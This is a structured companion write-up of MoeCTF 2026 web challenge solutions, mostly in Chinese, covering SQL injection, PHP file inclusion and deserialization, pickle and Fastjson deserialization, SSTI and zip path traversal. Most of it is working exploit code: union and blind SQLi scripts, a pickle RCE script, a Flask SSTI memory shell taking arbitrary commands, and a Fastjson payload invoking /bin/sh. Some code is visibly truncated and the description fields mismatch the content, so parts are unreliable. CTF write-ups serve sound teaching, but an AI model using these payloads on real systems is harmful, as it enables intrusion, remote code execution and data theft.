# MoeCTF 2026 Web WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A00B415C7DF50462`
> Repository: XDSEC/MoeCTF_2026
> Original path: official_writeups/web/MoeCTF 2026 Web方向 WriteUp.md
> Source: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/official_writeups/web/MoeCTF%202026%20Web方向%20WriteUp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** MoeCTF 2026
**Difficulty:** 

## Description

审计源代码发现全部为加密信息，同时发现加密代码，对key未知，这时候就需要爆破key，根据题目提示，key应该为学号，参考”查分系统“题目源代码，可以有一个相对小的爆破范围，进行爆破解密即可

## Concept

审计源代码发现全部为加密信息，同时发现加密代码，对key未知，这时候就需要爆破key，根据题目提示，key应该为学号，参考”查分系统“题目源代码，可以有一个相对小的爆破范围，进行爆破解密即可

## Objective

Reproduce the documented solution for MoeCTF 2026 Web WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 河湖小盗
- 江洋大盗
- 七狗免费小说
- 七狗免费小说 (command 2)

## Tools

python, file

## Phases

### analysis: 河湖小盗

考察SQL注入的联合查询，依次使用以下命令即可获取库名、表明、列名，最终拿到flag

Documented artifact:
-1 union select 1,database(),3
-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema = 'past_paper'
-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name = 'flag_table' and table_schema = 'past_paper'
-1 union select 1,group_concat(flag),3 from flag_table

### analysis: 江洋大盗

考察SQL注入的布尔盲注，参考脚本如下：

```python
import html
import sys
import urllib.parse
import urllib.request

SIGNAL = "高等数学"

def post_query(target, payload):
    data = urllib.parse.urlencode({"id": payload}).encode()
    req = urllib.request.Request(target, data=data, method="POST")
    with urllib.request.urlopen(req, timeout=8) as resp:
        return html.unescape(resp.read().decode("utf-8", errors="replace"))

def oracle(target, expression):
    payload = f"1 AND ({expression})"
    page = post_query(target, payload)
    return SIGNAL in page

def extract_length(target, expression, upper=256):
    lo, hi = 0, upper
    while lo ={mid}"):
            lo = mid
        else:
            hi = mid - 1
    return lo

def extract_char(target, expression, position):
    lo, hi = 32, 126
    while lo ={mid}"
        if oracle(target, condition):
            lo = mid
        else:
            hi = mid - 1
    return chr(lo)

def extract_string(target, label, expression, upper=256):
    length = extract_length(target, expression, upper=upper)
    value = ""
    for position in range(1, length + 1):
        value += extract_char(target, expression, position)
        print(f"{label}: {value}", flush=True)
    return value

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080/"
    expressions = [
        ("database", "database()", 64),
        (
            "tables",
            "SELECT GROUP_CONCAT(table_name ORDER BY table_name SEPARATOR ',') "
            "FROM information_schema.tables WHERE table_schema=database()",
            160,
        ),
        (
            "columns",
            "SELECT GROUP_CONCAT(column_name ORDER BY ordinal_position SEPARATOR ',') "
            "FROM information_schema.columns "
            "WHERE table_schema=database() AND table_name='flag_table'",
            128,
        ),
        ("flag", "SELECT GROUP_CONCAT(flag SEPARATOR ',') FROM flag_table", 200),
    ]

    results = {}
    for label, expression, upper in expressions:
        results[label] = extract_string(target, label, expression, upper=upper)
        print(f"[+] {label}: {results[label]}", flush=True)

    print(results["flag"])

if __name__ == "__main__":
    main()
```

### analysis: 七狗免费小说

考察php文件包含漏洞，审计flag章的源代码可以发现被编码后的黑名单，具体如下： 这里只需要换一种读取时采用的编码即可绕过，例：

```php
preg_match(
    '/http|https|env|\.\.|^\/|=\/|index|proc|input|data|convert|string|file/i',
    $file
)
```

### analysis: 七狗免费小说 (command 2)

考察php文件包含漏洞，审计flag章的源代码可以发现被编码后的黑名单，具体如下： 这里只需要换一种读取时采用的编码即可绕过，例：

Documented artifact:
php://filter/read=zlib.deflate/resource=flag.php

### analysis: 七狗收费小说

考察git泄露和php反序列化，先获取/.git泄露的源码，然后写POP链即可，参考构造如下：

```php
key = '';
$runner->value = null;
$runner->action = null;

$getter = new Diagnosis();
$getter->key = 'username';
$getter->value = $cmd;
$getter->action = $runner;

$info = new UserInfo();
$info->user = $getter;
$info->permission = '7';

$user = new User();
$user->username = $info;
$user->password = <REDACTED_SECRET>;
$user->secret_a = 0;
$user->secret_b =& $user->secret_a;

echo base64_encode(serialize($user)), PHP_EOL;
```

### analysis: 我爱发明

考察爬虫，以下是参考代码：

```python
import hashlib
import json
import re
import sys
from http.cookiejar import CookieJar
from urllib import request
from urllib.error import HTTPError
from urllib.parse import urljoin

def fetch(opener, url):
    with opener.open(url, timeout=8) as response:
        return response.read().decode("utf-8")

def post_json(opener, url, payload):
    data = json.dumps(payload).encode("utf-8")
    req = request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with opener.open(req, timeout=8) as response:
            return json.loads(response.read().decode("utf-8"))
    except HTTPError as exc:
        body = exc.read().decode("utf-8")
        try:
            return json.loads(body)
        except json.JSONDecodeError:
            raise RuntimeError(body) from exc

def extract_page_count(html):
    match = re.search(r"第\s+\d+\s*/\s*(\d+)\s+页", html)
    if not match:
        raise RuntimeError("cannot find archive page count")
    return int(match.group(1))

def extract_machine_links(html, base_url):
    links = []
    pattern = re.compile(r']*data-team="机械组"')
    for href in pattern.findall(html):
        links.append(urljoin(base_url, href))
    return links

def extract_code_if_accepted(html):
    if 'data-team="机械组"' not in html or 'data-status="通过"' not in html:
        return None
    match = re.search(r'class="inspection-code" data-code="([^"]+)"', html)
    return match.group(1) if match else None

def solve(base_url):
    base_url = base_url.rstrip("/") + "/"
    jar = CookieJar()
    opener = request.build_opener(request.HTTPCookieProcessor(jar))

    fetch(opener, urljoin(base_url, "stage/3"))
    first_archive = fetch(opener, urljoin(base_url, "archive?page=1"))
    page_count = extract_page_count(first_archive)

    codes = []
    for page in range(1, page_count + 1):
        if page == 1:
            archive_html = first_archive
        else:
            archive_html = fetch(opener, urljoin(base_url, f"archive?page={page}"))
        for detail_url in extract_machine_links(archive_html, base_url):
            detail_html = fetch(opener, detail_url)
            code = extract_code_if_accepted(detail_html)
            if code:
                codes.append(code)

    answer = hashlib.sha256("|".join(codes).encode("utf-8")).hexdigest()
    result = post_json(opener, urljoin(base_url, "api/finalize"), {"answer": answer})
    if not result.get("ok"):
        raise RuntimeError(result)
    return codes, answer, result["flag"]

def main():
    if len(sys.argv) != 2:
        print("usage: python solve.py http://host:port", file=sys.stderr)
        raise SystemExit(2)
    codes, answer, flag = solve(sys.argv[1])
    print(f"collected {len(codes)} codes")
    print(f"answer {answer}")
    print(f"flag {flag}")

if __name__ == "__main__":
    main()
```

### analysis: 日志系统

考察python pickle反序列化，利用反序列化时会执行\_\_reduce\_\_函数即可构造恶意序列化字符串，上传后即可获取flag，参考构造代码如下：

```python
# exploit.py
import pickle
import subprocess
import requests
import sys
from urllib.parse import urlparse, parse_qs

target = sys.argv[1].rstrip("/")

class RCE:
    def __reduce__(self):
        return (subprocess.getoutput, ("cat /flag",))

payload = pickle.dumps(RCE())

r = requests.post(
    target + "/import",
    files={"file": ("logs.pkl", payload, "application/octet-stream")},
    allow_redirects=False,
)

loc = r.headers.get("Location", "")
print("redirect:", loc)

msg = parse_qs(urlparse(loc).query).get("msg", [""])[0]
print(msg)
```

### analysis: 旧能源管理系统

无回显SSTI，题目无法出网，这里给出参考示例（此处为内存马，也可以建static，可自行了解） 然后GET方法传入cmd参数即可

```python
{{url_for.__globals__[
'__builtins__']['eval']("app.after_request_funcs.setdefault(None, []).append(lambda resp: CmdResp if request.args.get('cmd') and exec(\"global CmdResp;CmdResp=__import__(\'flask\').make_response(__import__(\'os\').popen(request.args.get(\'cmd\')).read())\")==None else resp)",{'request':url_for.__globals__['request'],'app':url_for.__globals__['sys'].modules['__main__'].__dict__['app']})}}
```

### analysis: 巧乐兹

考察Fastjson反序列化，关键点在于可以通过修改序列化字符串中@type的类型来人为操控反序列化后得到对象的属性，同时配置中给了白名单com.example.demo.，其子类MetricDTO存在危险方法，具体如下： 可以看到setValueByCommand函数中有明显的可利用点，根据JAVA的命名规则，我们只需传入一个包含参数名为ValueByCommand的包即可触发这一函数，进而调用/bin/sh执行shell命令，给出参考构造如下： 然后请求/api/v1/log即可拿到flag

```java
public class MetricDTO {
    private String key;
    private String value;

    public void setValue(String value) {
        this.value = value;
        Logger.info("set metric: '%s'='%s'", key, value);
    }

    public void setValueByCommand(String cmd) {
        ProcessBuilder pb = new ProcessBuilder();
        pb.command("/bin/sh", "-c", cmd);

        Process process = pb.start();

        InputStream in = process.getInputStream();
        this.setValue(
            new String(in.readAllBytes(), StandardCharsets.UTF_8)
        );
    }

    public void setValueByProperty(String key) {
        this.setValue(System.getProperty(key, ""));
    }
}
```

### analysis: 巧乐兹 (command 2)

考察Fastjson反序列化，关键点在于可以通过修改序列化字符串中@type的类型来人为操控反序列化后得到对象的属性，同时配置中给了白名单com.example.demo.，其子类MetricDTO存在危险方法，具体如下： 可以看到setValueByCommand函数中有明显的可利用点，根据JAVA的命名规则，我们只需传入一个包含参数名为ValueByCommand的包即可触发这一函数，进而调用/bin/sh执行shell命令，给出参考构造如下： 然后请求/api/v1/log即可拿到flag

Documented artifact:
{
  "@type": "com.example.demo.dto.MetricDTO",
  "valueByCommand": "cat /flag 2>&1"
}

### analysis: 千度网盘

先做一个用于”目录穿梭“的压缩文件，即自身内部包含文件结构的压缩文件，用于绕过普通文件调用时的防护，然后上传压缩包，最终写入plugins，因为PluginService 初始化时会创建一个类加载器： 这里的 URLClassLoader 把：./plugins作为类路径根目录。 同时，有以下代码： 会自动寻找Runnable插件并自动调用其run()方法，同时Java 的 ServiceLoader 需要一个服务描述文件： 文件内容写入插件类名： 所以最终插件目录结构必须是 ServiceLoader 读取服务文件后，会执行以下过程： 插件类只需要满足： 参考代码如下： 最后会有plugin-output.txt文件，下载即可获取flag

```java
private static final Path BASE =
    Path.of("./plugins").toAbsolutePath().normalize();

private final URLClassLoader classLoader;

public PluginService() throws IOException {
    classLoader = new URLClassLoader(
        new URL[]{BASE.toUri().toURL()},
        getClass().getClassLoader()
    );
}
```

**Expected:** META-INF/services/java.lang.Runnable
...
exploit.Pwn

### analysis: 千度网盘 (command 2)

先做一个用于”目录穿梭“的压缩文件，即自身内部包含文件结构的压缩文件，用于绕过普通文件调用时的防护，然后上传压缩包，最终写入plugins，因为PluginService 初始化时会创建一个类加载器： 这里的 URLClassLoader 把：./plugins作为类路径根目录。 同时，有以下代码： 会自动寻找Runnable插件并自动调用其run()方法，同时Java 的 ServiceLoader 需要一个服务描述文件： 文件内容写入插件类名： 所以最终插件目录结构必须是 ServiceLoader 读取服务文件后，会执行以下过程： 插件类只需要满足： 参考代码如下： 最后会有plugin-output.txt文件，下载即可获取flag

```java
ServiceLoader loader =
    ServiceLoader.load(Runnable.class, classLoader);

for (Runnable plugin : loader) {
    plugin.run();
}
```

**Expected:** META-INF/services/java.lang.Runnable
...
exploit.Pwn

## Source

- Repository: `XDSEC/MoeCTF_2026`
- Path: `official_writeups/web/MoeCTF 2026 Web方向 WriteUp.md`
- Commit: `2142bcfa264b78022aeb44c6eb187a6e2956c071`
- URL: https://github.com/XDSEC/MoeCTF_2026/blob/2142bcfa264b78022aeb44c6eb187a6e2956c071/official_writeups/web/MoeCTF%202026%20Web方向%20WriteUp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
